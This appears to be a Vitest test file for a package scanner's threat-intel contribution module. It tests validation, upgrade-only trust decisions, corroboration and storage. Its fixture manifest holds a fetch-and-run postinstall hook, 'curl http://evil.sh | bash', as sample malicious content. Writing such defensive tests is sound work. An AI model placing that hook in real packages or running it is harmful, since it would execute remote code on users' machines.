import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import crypto from 'crypto';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import {
  validateContribution,
  decideContribution,
  applyContribution,
  deriveContentIdFromManifest,
  MAX_CONTRIBUTION_MANIFEST_BYTES,
  MAX_ALERTS,
  MAX_DELTAS,
  type Contribution,
} from '../../lib/scanner/content_intel_contribution';
import {
  recordContentIntel,
  revokeContentIntel,
  lookupContentIntel,
  clearContentIntelCache,
  CONTENT_INTEL_SCANNER_VERSION,
  type ContentIntelRecord,
  type ContentIntelEvidence,
} from '../../lib/scanner/content_intel';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import { clearEvidencePool, getEvidenceObservations, getObservationsByPackage } from '../../lib/scanner/content_intel_evidence';
import { SIGNAL_TYPES, derivePackageIdentity } from '../../lib/scanner/signals';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';

const KEY_HEX = 'c'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-content-intel-contribution.db');

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
  `);
  return testDb;
}

function makeContribution(overrides: Partial<Contribution> = {}): Contribution {
  const manifest = JSON.stringify({
    name: 'evil',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence: ContentIntelEvidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    contentId: deriveContentIdFromManifest(manifest)!,
    manifest,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function bodyOf(c: Contribution): Record<string, unknown> {
  return { ...c };
}

describe('deriveContentIdFromManifest', () => {
  it('returns sha512:<hex> of the manifest UTF-8 bytes', () => {
    const manifest = 'hello';
    const expected = 'sha512:' + crypto.createHash('sha512').update(manifest, 'utf8').digest('hex');
    expect(deriveContentIdFromManifest(manifest)).toBe(expected);
    expect(deriveContentIdFromManifest('')).toBeNull();
  });
});

describe('validateContribution (fail-closed matrix)', () => {
  it('rejects non-record bodies', () => {
    for (const bad of [null, undefined, 42, 'x', [], true]) {
      expect(validateContribution(bad as never)).toEqual({ ok: false, error: 'Invalid request body.' });
    }
  });

  it('rejects a missing / empty / whitespace manifest', () => {
    const base = bodyOf(makeContribution());
    expect(validateContribution({ ...base, manifest: undefined })).toEqual({ ok: false, error: 'Manifest is required.' });
    expect(validateContribution({ ...base, manifest: '' })).toEqual({ ok: false, error: 'Manifest is required.' });
    expect(validateContribution({ ...base, manifest: '   ' })).toEqual({ ok: false, error: 'Manifest is required.' });
    expect(validateContribution({ ...base, manifest: 42 })).toEqual({ ok: false, error: 'Manifest is required.' });
  });

  it('rejects an oversized manifest', () => {
    const base = bodyOf(makeContribution());
    expect(validateContribution({ ...base, manifest: 'a'.repeat(MAX_CONTRIBUTION_MANIFEST_BYTES + 1) })).toEqual({
      ok: false,
      error: 'Manifest too large.',
    });
    const edgeManifest = 'a'.repeat(MAX_CONTRIBUTION_MANIFEST_BYTES);
    const edge = bodyOf(makeContribution({ manifest: edgeManifest, contentId: deriveContentIdFromManifest(edgeManifest)! }));
    expect(validateContribution(edge).ok).toBe(true);
  });

  it('rejects a malformed contentId', () => {
    const base = bodyOf(makeContribution());
    for (const bad of [undefined, '', 'not-an-sri', 'sha512:short', `sha512:${'g'.repeat(128)}`]) {
      expect(validateContribution({ ...base, contentId: bad })).toEqual({ ok: false, error: 'Malformed contentId.' });
    }
  });

  it('rejects an invalid state', () => {
    const base = bodyOf(makeContribution());
    for (const bad of [undefined, 'UNKNOWN', 'REVOKED', 'SCANNING', 'SAFE']) {
      expect(validateContribution({ ...base, state: bad })).toEqual({ ok: false, error: 'Invalid state.' });
    }
  });

  it('rejects an invalid scannerVersion (empty or > 64 chars)', () => {
    const base = bodyOf(makeContribution());
    expect(validateContribution({ ...base, scannerVersion: undefined })).toEqual({ ok: false, error: 'Invalid scannerVersion.' });
    expect(validateContribution({ ...base, scannerVersion: '' })).toEqual({ ok: false, error: 'Invalid scannerVersion.' });
    expect(validateContribution({ ...base, scannerVersion: 'x'.repeat(65) })).toEqual({ ok: false, error: 'Invalid scannerVersion.' });
    expect(validateContribution({ ...base, scannerVersion: 'x'.repeat(64) }).ok).toBe(true);
  });

  it('rejects invalid evidence: missing record, bad risk, bad manifestHash, bad alerts shape', () => {
    const base = bodyOf(makeContribution());
    const ev = makeContribution().evidence;
    expect(validateContribution({ ...base, evidence: undefined })).toEqual({ ok: false, error: 'Invalid evidence.' });
    expect(validateContribution({ ...base, evidence: { ...ev, risk: 'extreme' } })).toEqual({
      ok: false,
      error: 'Invalid evidence.',
    });
    expect(validateContribution({ ...base, evidence: { ...ev, manifestHash: 'nope' } })).toEqual({
      ok: false,
      error: 'Invalid evidence.',
    });
    expect(validateContribution({ ...base, evidence: { ...ev, manifestHash: 'a'.repeat(23) } })).toEqual({
      ok: false,
      error: 'Invalid evidence.',
    });
    expect(validateContribution({ ...base, evidence: { ...ev, alerts: 'nope' } })).toEqual({
      ok: false,
      error: 'Invalid evidence.',
    });
    const badAlert = { ...ev, alerts: [{ type: 'T', severity: 'CRITICAL', riskLevel: 'high', message: 'm' }] };
    expect(validateContribution({ ...base, evidence: badAlert })).toEqual({ ok: false, error: 'Invalid evidence.' });
  });

  it('rejects alerts with an unknown severity value', () => {
    const base = bodyOf(makeContribution());
    const ev = makeContribution().evidence;
    const withBadSeverity = {
      ...ev,
      manifestHash: reputationManifestHash(
        [{ type: 'T', severity: 'BOGUS' as never, riskLevel: 5, message: 'm' } as never],
        []
      ),
      alerts: [{ type: 'T', severity: 'BOGUS', riskLevel: 5, message: 'm' }],
    };
    expect(validateContribution({ ...base, evidence: withBadSeverity })).toEqual({
      ok: false,
      error: 'Invalid evidence.',
    });
  });

  it('rejects alerts with out-of-range or non-finite riskLevel', () => {
    const base = bodyOf(makeContribution());
    const ev = makeContribution().evidence;
    for (const riskLevel of [11, -1, Infinity, NaN]) {
      const alerts = [{ type: 'T', severity: 'CRITICAL', riskLevel, message: 'm' }];
      const withBadRisk = { ...ev, alerts, manifestHash: reputationManifestHash(alerts as never, []) };
      expect(validateContribution({ ...base, evidence: withBadRisk })).toEqual({
        ok: false,
        error: 'Invalid evidence.',
      });
    }
  });

  it('rejects more than MAX_ALERTS / MAX_DELTAS', () => {
    const base = bodyOf(makeContribution());
    const ev = makeContribution().evidence;
    const manyAlerts: RegistryManifestAlert[] = Array.from({ length: MAX_ALERTS + 1 }, () => ({
      type: 'T',
      severity: 'INFO',
      riskLevel: 0,
      message: 'm',
    }));
    expect(validateContribution({ ...base, evidence: { ...ev, alerts: manyAlerts } })).toEqual({
      ok: false,
      error: 'Too many alerts.',
    });
    const manyDeltas: RegistryManifestAlert[] = Array.from({ length: MAX_DELTAS + 1 }, () => ({
      type: 'T',
      severity: 'INFO',
      riskLevel: 0,
      message: 'm',
    }));
    expect(validateContribution({ ...base, evidence: { ...ev, deltas: manyDeltas } })).toEqual({
      ok: false,
      error: 'Too many deltas.',
    });
    const atLimit: RegistryManifestAlert[] = Array.from({ length: MAX_ALERTS }, () => ({
      type: 'T',
      severity: 'INFO',
      riskLevel: 0,
      message: 'm',
    }));
    const hash = reputationManifestHash(atLimit, []);
    expect(validateContribution({ ...base, evidence: { ...ev, alerts: atLimit, manifestHash: hash } }).ok).toBe(true);
  });

  it('rejects a contentId that does not match the manifest', () => {
    const base = bodyOf(makeContribution());
    const otherContentId = deriveContentIdFromManifest(JSON.stringify({ name: 'other' }))!;
    expect(validateContribution({ ...base, contentId: otherContentId })).toEqual({
      ok: false,
      error: 'contentId does not match manifest.',
    });
  });

  it('rejects a manifestHash that does not hash the alerts and deltas', () => {
    const base = bodyOf(makeContribution());
    const ev = makeContribution().evidence;
    expect(validateContribution({ ...base, evidence: { ...ev, manifestHash: 'b'.repeat(24) } })).toEqual({
      ok: false,
      error: 'manifestHash does not match evidence.',
    });
  });

  it('accepts a canonical sha512:<hex> contentId and canonicalizes to lowercase', () => {
    const c = makeContribution();
    const res = validateContribution(bodyOf(c));
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.contentId).toBe(c.contentId);
    expect(res.contribution.contentId).toMatch(/^sha512:[0-9a-f]{128}$/);
    expect(res.contribution.state).toBe('MALICIOUS');
    expect(res.contribution.evidence.alerts).toHaveLength(1);
  });

  it('accepts a raw SRI contentId and canonicalizes to sha512:<hex>', () => {
    const c = makeContribution();
    const sri = `sha512-${crypto.createHash('sha512').update(c.manifest, 'utf8').digest('base64')}`;
    const res = validateContribution({ ...bodyOf(c), contentId: sri });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.contentId).toBe(c.contentId);
  });

  it('accepts uppercase hex contentId and canonicalizes to lowercase', () => {
    const c = makeContribution();
    const upper = 'sha512:' + c.contentId.slice('sha512:'.length).toUpperCase();
    const res = validateContribution({ ...bodyOf(c), contentId: upper });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.contentId).toBe(c.contentId);
  });
});

function fakeExisting(state: ContentIntelRecord['state']): ContentIntelRecord {
  return { state } as ContentIntelRecord;
}

describe('decideContribution (only-upgrades trust decision)', () => {
  const malicious = makeContribution({ state: 'MALICIOUS' });
  const suspicious = makeContribution({ state: 'SUSPICIOUS' });
  const knownSafe = makeContribution({ state: 'KNOWN_SAFE' });

  it('new record (no existing) → first_analysis applied from UNKNOWN', () => {
    expect(decideContribution(null, malicious)).toEqual({
      applied: true,
      state: 'MALICIOUS',
      previousState: 'UNKNOWN',
      trigger: 'first_analysis',
    });
  });

  it('upgrade UNKNOWN → MALICIOUS is applied', () => {
    expect(decideContribution(fakeExisting('UNKNOWN'), malicious).applied).toBe(true);
  });

  it('equal SUSPICIOUS → SUSPICIOUS is applied (reaffirm)', () => {
    expect(decideContribution(fakeExisting('SUSPICIOUS'), suspicious)).toEqual({
      applied: true,
      state: 'SUSPICIOUS',
      previousState: 'SUSPICIOUS',
      trigger: 'reanalysis',
    });
  });

  it('upgrade SUSPICIOUS → MALICIOUS is applied', () => {
    expect(decideContribution(fakeExisting('SUSPICIOUS'), malicious)).toEqual({
      applied: true,
      state: 'MALICIOUS',
      previousState: 'SUSPICIOUS',
      trigger: 'reanalysis',
    });
  });

  it('downgrade MALICIOUS → SUSPICIOUS is rejected, record unchanged', () => {
    expect(decideContribution(fakeExisting('MALICIOUS'), suspicious)).toEqual({
      applied: false,
      reason: 'downgrade-rejected',
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
    });
  });

  it('downgrade MALICIOUS → KNOWN_SAFE is rejected', () => {
    expect(decideContribution(fakeExisting('MALICIOUS'), knownSafe)).toMatchObject({
      applied: false,
      reason: 'downgrade-rejected',
    });
  });

  it('downgrade SUSPICIOUS → KNOWN_SAFE is rejected', () => {
    expect(decideContribution(fakeExisting('SUSPICIOUS'), knownSafe)).toEqual({
      applied: false,
      reason: 'downgrade-rejected',
      state: 'SUSPICIOUS',
      previousState: 'SUSPICIOUS',
    });
  });

  it('REVOKED existing → revoked-content rejected even for MALICIOUS', () => {
    expect(decideContribution(fakeExisting('REVOKED'), malicious)).toEqual({
      applied: false,
      reason: 'revoked-content',
      state: 'REVOKED',
      previousState: 'REVOKED',
    });
  });

  it('verified record → verified-record rejected even for an equal or stronger contribution', () => {
    expect(decideContribution({ state: 'MALICIOUS', verified: true } as ContentIntelRecord, malicious)).toEqual({
      applied: false,
      reason: 'verified-record',
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
    });
    expect(decideContribution({ state: 'KNOWN_SAFE', verified: true } as ContentIntelRecord, malicious)).toEqual({
      applied: false,
      reason: 'verified-record',
      state: 'KNOWN_SAFE',
      previousState: 'KNOWN_SAFE',
    });
  });
});

describe('applyContribution (persists verified:false, never downgrades)', () => {
  beforeEach(() => {
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  it('new record → first_analysis applied with verified:false persisted', () => {
    const c = makeContribution();
    const res = applyContribution(c);
    expect(res).toMatchObject({
      applied: true,
      state: 'MALICIOUS',
      previousState: 'UNKNOWN',
    });
    expect(res.record?.verified).toBe(false);
    const stored = lookupContentIntel(c.contentId);
    expect(stored?.state).toBe('MALICIOUS');
    expect(stored?.verified).toBe(false);
    expect(stored?.signer).toBe('sentinel-cloud');
  });

  it('an identical re-submission is a duplicate NO-OP: applied:false reason duplicate, record untouched', () => {
    const c = makeContribution();
    const first = applyContribution(c);
    expect(first.applied).toBe(true);
    const res = applyContribution(c);
    expect(res).toEqual({
      applied: false,
      reason: 'duplicate',
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
    });
    expect(res.record).toBeUndefined();
    expect(res.newObservation).toBeUndefined();
    expect(lookupContentIntel(c.contentId)?.state).toBe('MALICIOUS');
  });

  it('equal SUSPICIOUS → SUSPICIOUS applied (reaffirm) with NEW evidence', () => {
    const c = makeContribution({ state: 'SUSPICIOUS' });
    applyContribution(c);
    const alerts: RegistryManifestAlert[] = [
      { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'different-message' },
    ];
    const deltas: never[] = [];
    const reaffirmEvidence: ContentIntelEvidence = {
      risk: 'critical',
      manifestHash: reputationManifestHash(alerts, deltas),
      alerts,
      deltas,
    };
    const reaffirm = { ...c, evidence: reaffirmEvidence };
    const res = applyContribution(reaffirm);
    expect(res).toMatchObject({
      applied: true,
      state: 'SUSPICIOUS',
      previousState: 'SUSPICIOUS',
      newObservation: true,
    });
    expect(res.corroborated).toBeUndefined();
    expect(lookupContentIntel(c.contentId)?.state).toBe('SUSPICIOUS');
  });

  it('a rank upgrade is pending-corroboration until a SECOND distinct contributor arrives', () => {
    const c = makeContribution({ state: 'SUSPICIOUS' });
    const first = applyContribution(c, { subjectId: 'scanner-a' });
    expect(first.applied).toBe(true);
    expect(first.state).toBe('SUSPICIOUS');

    // Same contributor, stronger state: observation kept, canonical held.
    const solo = applyContribution({ ...c, state: 'MALICIOUS' }, { subjectId: 'scanner-a' });
    expect(solo).toMatchObject({
      applied: false,
      reason: 'pending-corroboration',
      state: 'SUSPICIOUS',
      previousState: 'SUSPICIOUS',
      newObservation: true,
    });
    expect(lookupContentIntel(c.contentId)?.state).toBe('SUSPICIOUS');

    // Distinct contributor, DIFFERENT evidence for the same decisive state.
    const alerts: RegistryManifestAlert[] = [
      { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'second-observer' },
    ];
    const deltas: never[] = [];
    const secondEvidence: ContentIntelEvidence = {
      risk: 'critical',
      manifestHash: reputationManifestHash(alerts, deltas),
      alerts,
      deltas,
    };
    const second = applyContribution(
      { ...c, state: 'MALICIOUS', evidence: secondEvidence },
      { subjectId: 'scanner-b' },
    );
    expect(second).toMatchObject({
      applied: true,
      state: 'MALICIOUS',
      previousState: 'SUSPICIOUS',
      corroborated: true,
      newObservation: true,
    });
    expect(lookupContentIntel(c.contentId)?.state).toBe('MALICIOUS');
    expect(lookupContentIntel(c.contentId)?.verified).toBe(false);
  });

  it('the SAME contributor twice (different evidence) cannot corroborate an upgrade', () => {
    const c = makeContribution({ state: 'SUSPICIOUS' });
    applyContribution(c, { subjectId: 'scanner-a' });
    const mk = (message: string): ContentIntelEvidence => {
      const alerts: RegistryManifestAlert[] = [{ type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message }];
      const deltas: never[] = [];
      return { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
    };
    applyContribution({ ...c, state: 'MALICIOUS', evidence: mk('obs-1') }, { subjectId: 'scanner-a' });
    const res = applyContribution({ ...c, state: 'MALICIOUS', evidence: mk('obs-2') }, { subjectId: 'scanner-a' });
    expect(res).toMatchObject({ applied: false, reason: 'pending-corroboration' });
    expect(lookupContentIntel(c.contentId)?.state).toBe('SUSPICIOUS');
  });

  it('downgrade is rejected and the stored record is unchanged', () => {
    const c = makeContribution({ state: 'MALICIOUS' });
    applyContribution(c);
    const res = applyContribution(makeContribution({ manifest: c.manifest, contentId: c.contentId, state: 'KNOWN_SAFE' }));
    expect(res).toMatchObject({ applied: false, reason: 'downgrade-rejected', state: 'MALICIOUS', previousState: 'MALICIOUS' });
    expect(lookupContentIntel(c.contentId)?.state).toBe('MALICIOUS');
  });

  it('downgrade MALICIOUS → SUSPICIOUS rejected, record unchanged', () => {
    const c = makeContribution({ state: 'MALICIOUS' });
    applyContribution(c);
    const res = applyContribution(makeContribution({ manifest: c.manifest, contentId: c.contentId, state: 'SUSPICIOUS' }));
    expect(res.reason).toBe('downgrade-rejected');
    expect(lookupContentIntel(c.contentId)?.state).toBe('MALICIOUS');
  });

  it('REVOKED existing → revoked-content rejected even for MALICIOUS', () => {
    const c = makeContribution();
    recordContentIntel({
      contentId: c.contentId,
      state: 'KNOWN_SAFE',
      evidence: c.evidence,
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });
    revokeContentIntel(c.contentId);
    const res = applyContribution(c);
    expect(res).toEqual({ applied: false, reason: 'revoked-content', state: 'REVOKED', previousState: 'REVOKED' });
    expect(lookupContentIntel(c.contentId)?.state).toBe('REVOKED');
  });

  it('disabled → reason disabled', () => {
    vi.stubEnv('SENTINEL_CONTENT_INTEL', '0');
    const res = applyContribution(makeContribution());
    expect(res).toEqual({ applied: false, reason: 'disabled', state: 'UNKNOWN', previousState: 'UNKNOWN' });
  });

  it('verified record → verified-record rejected, record keeps verified:true and state', () => {
    const c = makeContribution();
    recordContentIntel({
      contentId: c.contentId,
      state: 'MALICIOUS',
      evidence: c.evidence,
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });
    const before = lookupContentIntel(c.contentId);
    expect(before?.verified).toBe(true);
    const res = applyContribution(c);
    expect(res).toEqual({ applied: false, reason: 'verified-record', state: 'MALICIOUS', previousState: 'MALICIOUS' });
    const after = lookupContentIntel(c.contentId);
    expect(after?.verified).toBe(true);
    expect(after?.state).toBe('MALICIOUS');
  });

  it('stores signals + derived package identity in the pool', () => {
    const c = makeContribution();
    const res = applyContribution(
      {
        ...c,
        signals: ['download', 'network'],
        identity: { ecosystem: 'npm', package: 'evil-pkg', version: '1.0.0', packageHash: 'pkg-hash' },
      },
      { subjectId: 'scanner-signals' },
    );
    expect(res.applied).toBe(true);

    const obs1 = getEvidenceObservations(c.contentId)[0];
    expect(obs1.signals).toEqual(['download', 'network']);
    expect(obs1.identity?.packageIdentity).toBe('npm/evil-pkg@1.0.0');
    expect(obs1.identity?.packageIdentityHash).toBe(
      derivePackageIdentity({ ecosystem: 'npm', package: 'evil-pkg', version: '1.0.0' }).packageIdentityHash,
    );

    const byPkg = getObservationsByPackage(obs1.identity!.packageIdentityHash);
    expect(byPkg).toHaveLength(1);
    expect(byPkg[0].contentId).toBe(c.contentId);
    expect(byPkg[0].identity?.packageHash).toBe('pkg-hash');
  });

  it('legacy contributions without signals or identity still apply and store empty metadata', () => {
    const c = makeContribution();
    const res = applyContribution(c, { subjectId: 'scanner-legacy' });
    expect(res.applied).toBe(true);
    const obs1 = getEvidenceObservations(c.contentId)[0];
    expect(obs1.signals ?? []).toEqual([]);
    expect(obs1.identity).toBeUndefined();
    expect(getObservationsByPackage('nonexistent')).toHaveLength(0);
  });
});

describe('N3.2 validateContribution signals + identity (additive, backward compatible)', () => {
  it('accepts valid signals, dedupes, and sorts them canonically', () => {
    const body = bodyOf(makeContribution());
    const res = validateContribution({
      ...body,
      evidence: { ...(body.evidence as Record<string, unknown>), signals: ['download', 'network', 'download'] },
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.signals).toEqual(['download', 'network']);
    // signals are pool metadata — never stored inside the evidence object.
    expect((res.contribution.evidence as unknown as Record<string, unknown>).signals).toBeUndefined();
  });

  it('rejects signals outside the closed taxonomy', () => {
    const body = bodyOf(makeContribution());
    for (const bad of ['not-a-signal', 'network ', 'NETWORK', '', 42, null]) {
      const res = validateContribution({
        ...body,
        evidence: { ...(body.evidence as Record<string, unknown>), signals: [bad] },
      });
      expect(res).toEqual({ ok: false, error: 'Invalid evidence.' });
    }
  });

  it('rejects more than 32 signals, non-array signals, and signals with control chars', () => {
    const body = bodyOf(makeContribution());
    const tooMany = Array.from({ length: 33 }, (_, i) => SIGNAL_TYPES[i % SIGNAL_TYPES.length]);
    expect(
      validateContribution({ ...body, evidence: { ...(body.evidence as Record<string, unknown>), signals: tooMany } }),
    ).toEqual({ ok: false, error: 'Invalid evidence.' });
    expect(
      validateContribution({ ...body, evidence: { ...(body.evidence as Record<string, unknown>), signals: 'network' } }),
    ).toEqual({ ok: false, error: 'Invalid evidence.' });
    expect(
      validateContribution({ ...body, evidence: { ...(body.evidence as Record<string, unknown>), signals: ['network\u0000'] } }),
    ).toEqual({ ok: false, error: 'Invalid evidence.' });
    const atLimit = Array.from({ length: 32 }, (_, i) => SIGNAL_TYPES[i % SIGNAL_TYPES.length]);
    const ok = validateContribution({ ...body, evidence: { ...(body.evidence as Record<string, unknown>), signals: atLimit } });
    expect(ok.ok).toBe(true);
  });

  it('accepts a valid identity (trimmed, lowercased ecosystem, optional version/packageHash)', () => {
    const body = bodyOf(makeContribution());
    const res = validateContribution({
      ...body,
      identity: { ecosystem: '  NPM ', package: '  evil-pkg ', version: ' 1.0.0 ', packageHash: 'abc123' },
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.identity).toEqual({
      ecosystem: 'npm',
      package: 'evil-pkg',
      version: '1.0.0',
      packageHash: 'abc123',
    });
  });

  it('accepts an identity with only ecosystem + package (version/packageHash optional)', () => {
    const body = bodyOf(makeContribution());
    const res = validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'evil-pkg' } });
    expect(res.ok).toBe(true);
  });

  it('rejects an identity missing ecosystem or package', () => {
    const body = bodyOf(makeContribution());
    expect(validateContribution({ ...body, identity: {} })).toEqual({ ok: false, error: 'Invalid identity.' });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm' } })).toEqual({ ok: false, error: 'Invalid identity.' });
    expect(validateContribution({ ...body, identity: { package: 'evil-pkg' } })).toEqual({ ok: false, error: 'Invalid identity.' });
    expect(validateContribution({ ...body, identity: { ecosystem: '', package: 'evil-pkg' } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: '   ' } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
  });

  it('rejects a bad ecosystem charset, oversized fields, non-string types, and control chars', () => {
    const body = bodyOf(makeContribution());
    for (const ecosystem of ['npm!', 'npm pkg', 'npm@evil', 'a'.repeat(33)]) {
      expect(validateContribution({ ...body, identity: { ecosystem, package: 'evil-pkg' } })).toEqual({
        ok: false,
        error: 'Invalid identity.',
      });
    }
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'x'.repeat(129) } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'evil-pkg', version: 'x'.repeat(129) } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'evil-pkg', packageHash: 'x'.repeat(129) } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'evil-pkg\u0001' } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: { ecosystem: 'npm', package: 'evil-pkg', version: 5 } })).toEqual({
      ok: false,
      error: 'Invalid identity.',
    });
    expect(validateContribution({ ...body, identity: 'npm' })).toEqual({ ok: false, error: 'Invalid identity.' });
  });

  it('legacy contributions WITHOUT signals or identity remain valid (backward compatible)', () => {
    const base = bodyOf(makeContribution());
    const res = validateContribution(base);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.contribution.signals).toBeUndefined();
    expect(res.contribution.identity).toBeUndefined();
  });
});
